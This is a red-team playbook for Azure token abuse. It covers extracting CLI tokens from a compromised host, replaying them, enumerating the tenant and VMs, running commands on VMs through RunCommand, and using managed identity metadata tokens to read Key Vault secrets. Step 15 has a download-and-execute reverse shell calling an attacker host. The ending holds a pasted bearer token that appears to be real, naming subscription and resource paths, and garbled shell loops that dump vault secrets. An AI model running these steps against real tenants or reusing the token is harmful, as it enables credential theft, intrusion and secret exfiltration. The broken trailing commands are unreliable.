# Azure Token Abuse & Managed Identity – Red Team Playbook

This playbook demonstrates how a red team operator can abuse Azure authentication tokens from a compromised machine to enumerate Azure infrastructure and execute commands on cloud resources.

Scenario:

• Attacker compromises a Windows machine  
• Victim is logged into Azure (Azure CLI or Portal)  
• Attacker extracts authentication token  
• Token is reused from attacker machine  
• Azure infrastructure is enumerated  
• Commands executed on Azure VM using RunCommand  
• Managed Identity tokens abused from compromised VM

---

# MITRE ATT&CK Mapping

| Phase | Technique | ID |
|------|-----------|----|
Credential Access | Credentials from Password Stores | T1555 |
Credential Access | Access Token Manipulation | T1528 |
Defense Evasion | Use Alternate Authentication Material | T1550 |
Discovery | Cloud Infrastructure Discovery | T1580 |
Discovery | Cloud Service Discovery | T1526 |
Execution | Command and Scripting Interpreter | T1059 |
Execution | Remote Services | T1021 |
Collection | Data from Cloud Storage | T1530 |

---

# Attack Flow

Compromised Host → Extract Token → Pass Token → Enumerate Azure → Execute Remote Commands → Abuse Managed Identity

---

# Step 1 – Identify Azure Login on Compromised Host

Check if Azure CLI is installed and logged in.

```
az account show
```

If logged in you will see:

```
{
 "environmentName": "AzureCloud",
 "tenantId": "xxxx",
 "user": {
   "name": "user@company.com"
 }
}
```

---

# Step 2 – Locate Azure Token Cache

Azure CLI stores authentication tokens locally.

Windows location:

```
C:\Users\<USER>\.azure\
```

Important files:

```
accessTokens.json
azureProfile.json
msal_token_cache.json
```

List them using PowerShell.

```
dir $env:USERPROFILE\.azure
```

---

# Step 3 – Extract Access Token via Azure CLI

```
az account get-access-token
```

Extract token only.

```
$token = az account get-access-token --query accessToken -o tsv
```

Print token.

```
echo $token
```

---

# Step 4 – Extract Token from Cache File

```
$tokens = Get-Content "$env:USERPROFILE\.azure\accessTokens.json" | ConvertFrom-Json
$tokens.accessToken
```

Save token.

```
Set-Content token.txt $tokens.accessToken
```

Attacker copies token to attacker machine.

---

# Step 5 – Prepare Attacker Machine (Kali)

Install Azure CLI.

```
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
```

Verify.

```
az version
```

---

# Step 6 – Test Stolen Token

Store token.

```
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1Ni..."
```

Test token with Microsoft Graph.

```
curl https://graph.microsoft.com/v1.0/me \
-H "Authorization: Bearer $TOKEN"
```

If valid user information will be returned.

---

# Step 7 – Identify Tenant Information

```
curl https://graph.microsoft.com/v1.0/organization \
-H "Authorization: Bearer $TOKEN"
```

Collect:

• Tenant ID  
• Organization name  
• Domain  

---

# Step 8 – Enumerate Azure Subscriptions

```
az account list
```

Set subscription.

```
az account set --subscription <SUB_ID>
```

---

# Step 9 – Enumerate Resource Groups

```
az group list -o table
```

---

# Step 10 – Enumerate Virtual Machines

```
az vm list -o table
```

---

# Step 11 – Enumerate Role Assignments

Identify privilege level.

```
az role assignment list
```

Look for roles:

• Owner  
• Contributor  
• Reader  

---

# Step 12 – Install ROADrecon (Azure AD Enumeration)

Create Python virtual environment.

```
python3 -m venv azure-redteam
```

Activate environment.

```
source azure-redteam/bin/activate
```

Install tool.

```
pip install roadtools
```

---

# Step 13 – Collect Azure AD Data

```
roadrecon gather
```

Database generated.

```
roadrecon.db
```

---

# Step 14 – Launch ROADrecon GUI

```
roadrecon gui -d roadrecon.db
```

Open browser.

```
http://127.0.0.1:5000
```

Analyze:

• Users  
• Groups  
• Service Principals  
• Role assignments  

---

# Step 15 – Remote Command Execution on Azure VM

If attacker has **Contributor role**, Azure allows execution of commands using RunCommand.

List VMs.

```
az vm list -o table
```

Execute command.

```
az vm run-command invoke \
--resource-group <RG_NAME> \
--name <VM_NAME> \
--command-id RunPowerShellScript \
--scripts "whoami"
```

Example reverse shell.

```
az vm run-command invoke \
--resource-group <RG_NAME> \
--name <VM_NAME> \
--command-id RunPowerShellScript \
--scripts "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/beacon.ps1')"
```

---

# Step 16 – Managed Identity Abuse

If the compromised VM has **Managed Identity enabled**, attackers can request tokens from the metadata service.

Check metadata service.

```
curl -H Metadata:true \
"http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

---

# Step 17 – Request Managed Identity Token

```
curl -H Metadata:true \
"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

Extract token.

```
TOKEN=$(curl -H Metadata:true \
"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
| jq -r '.access_token')
```

---

# Step 18 – Enumerate Azure Resources Using Managed Identity

```
curl https://management.azure.com/subscriptions?api-version=2021-01-01 \
-H "Authorization: Bearer $TOKEN"
```

---

# Step 19 – Enumerate Key Vault

```
curl https://management.azure.com/subscriptions/<SUB_ID>/providers/Microsoft.KeyVault/vaults?api-version=2021-10-01 \
-H "Authorization: Bearer $TOKEN"
```

---

# Step 20 – Extract Key Vault Secrets

Request vault token.

```
VAULT_TOKEN=$(curl -H Metadata:true \
"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" \
| jq -r '.access_token')
```

List secrets.

```
curl https://<VAULT_NAME>.vault.azure.net/secrets?api-version=7.3 \
-H "Authorization: Bearer $VAULT_TOKEN"
```

---

# Detection Opportunities

Defenders should monitor:

• Azure CLI usage from unusual IP addresses  
• Azure RunCommand activity  
• IMDS metadata token requests  
• Microsoft Graph enumeration  
• abnormal Key Vault access  

---

# Summary

A stolen Azure access token allows attackers to:

• authenticate without password or MFA  
• enumerate Azure infrastructure  
• execute commands on Azure VMs  
• abuse managed identities  
• extract secrets from Key Vault  

-------------------------------------
`eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJjZmE4YjMzOS04MmEyLTQ3MWEtYTNjOS0wZmMwYmU3YTQwOTMiLCJpc3MiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWF0IjoxNzc2MTUxNTc2LCJuYmYiOjE3NzYxNTE1NzYsImV4cCI6MTc3NjIzODI3NiwiYWlvIjoiQVNRQTIvOGJBQUFBYXBoampBM3lxcCt0ZTdIUHhJTDZzNTdTM0VIa3lVZzF3ZlQvTHgzSThmZz0iLCJhcHBpZCI6IjVlZDdlNDc5LTU4NmUtNGM2My1hYjRiLTFiZTFiZDAyMTk2NCIsImFwcGlkYWNyIjoiMiIsImdyb3VwcyI6WyIzNzc5OGYxZC1hMjQxLTQwNjYtODU2Yi04ZjllNTZhZGJmN2YiXSwiaWRwIjoiaHR0cHM6Ly9zdHMud2luZG93cy5uZXQvZTQzMjE5OTYtNjFhYy00NjNjLWJiMWYtN2Y1ODI4YmQzZjM2LyIsImlkdHlwIjoiYXBwIiwib2lkIjoiOTVlOTYzNjYtZTQ2MC00NzYxLWFjODktNTBmMTczZGQwOTJiIiwicmgiOiIxLkFCY0FsaGt5NUt4aFBFYTdIMzlZS0wwX05qbXpxTS1pZ2hwSG84a1B3TDU2UUpNQUFBQVhBQS4iLCJzdWIiOiI5NWU5NjM2Ni1lNDYwLTQ3NjEtYWM4OS01MGYxNzNkZDA5MmIiLCJ0aWQiOiJlNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYiLCJ1dGkiOiJfMVkxVVhxaDhVMkljN1RWLWpxNEFRIiwidmVyIjoiMS4wIiwieG1zX2FjdF9mY3QiOiIzIDkiLCJ4bXNfYXpfcmlkIjoiL3N1YnNjcmlwdGlvbnMvY2JiN2YwNjctMjNiYS00MjQ3LWI5OTUtNmU2ODQ4ZTBlZWMzL3Jlc291cmNlZ3JvdXBzL3Z6LWl0LW5wLWsyMHYtZGV2LXJlZHRlYW0vcHJvdmlkZXJzL01pY3Jvc29mdC5Db21wdXRlL3ZpcnR1YWxNYWNoaW5lcy8wMWsyMHZwZW50c3R2bTMiLCJ4bXNfZnRkIjoiRFVKS1lxMGFJdHoxOVAxdWhCdWVBYUxLWC1MR2t4SGN3ZVdJaDdabUk0QUJkWE5sWVhOME1pMWtjMjF6IiwieG1zX2lkcmVsIjoiNyAzMiIsInhtc19taXJpZCI6Ii9zdWJzY3JpcHRpb25zL2NiYjdmMDY3LTIzYmEtNDI0Ny1iOTk1LTZlNjg0OGUwZWVjMy9yZXNvdXJjZWdyb3Vwcy92ei1pdC1ucC1rMjB2LWRldi1lYXN0dXMyLWFwcC1yZy9wcm92aWRlcnMvTWljcm9zb2Z0Lk1hbmFnZWRJZGVudGl0eS91c2VyQXNzaWduZWRJZGVudGl0aWVzL3Z6aXRucGsyMHZkZXZlbWkiLCJ4bXNfcmQiOiIwLjQyTGxZQkppRkJjUzRlQVVFZ2pMMFg3TUhyclVaNWtqb3lKRHlrdG1JUkVPYmlHQldFXzd3NlYzVmkxeTIydC01cFhVN0JjQSIsInhtc19zdWJfZmN0IjoiOSAzIn0.lf2CKYcUv70ii8yj1pbzgLxzF9TXeIjDdb-cj-kGmExECcX0kXMNJpAIvR5fSQir6KarjU5K-3ErkbJEjl99n8GI_5ystElkC6Az5Ahb_9581H1XWLy5pvTvsXORnfPukxdGb_p0w5NdxFBlfywkIDlNFPjumm1PhbDg0ZKKPVX0AoQunPctC3x_p38EiqHAPnEmD4TNGlPLti_nqoYn-LdEJIeeHOKze3CRhFbU3SBDquTSrJvj6WCQPRMOoTrthu1GR858C5pPFl325ClpoEoMwRuSjGCoBg6fphmr4-Dms_tokfPfu2SW0065KFzhTObL-xJ371fnJoX3QOu2-Q`

`SECRETS=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets?api-version=7.4" | jq -r '.value[].id' | awk awk -F'/' '{print $NF}')`
                                                                                                                                                             
`┌──(shajith002㉿sacapjhiva002)-[~/Desktop/azure-redteam]`
`└─$ for forRET in $SECRETS; do; do`
    `VALUE=$(curl -s -H "Authorization: Bearer $KV_TOKEN2" "https://vz-it-np-k20v-e-kv.vault.azure.net/secrets/$SECRET?api-version=7.4" | jq -r '.value')`
    `echo "Secret: $SECRET | Value: $VALUE"`
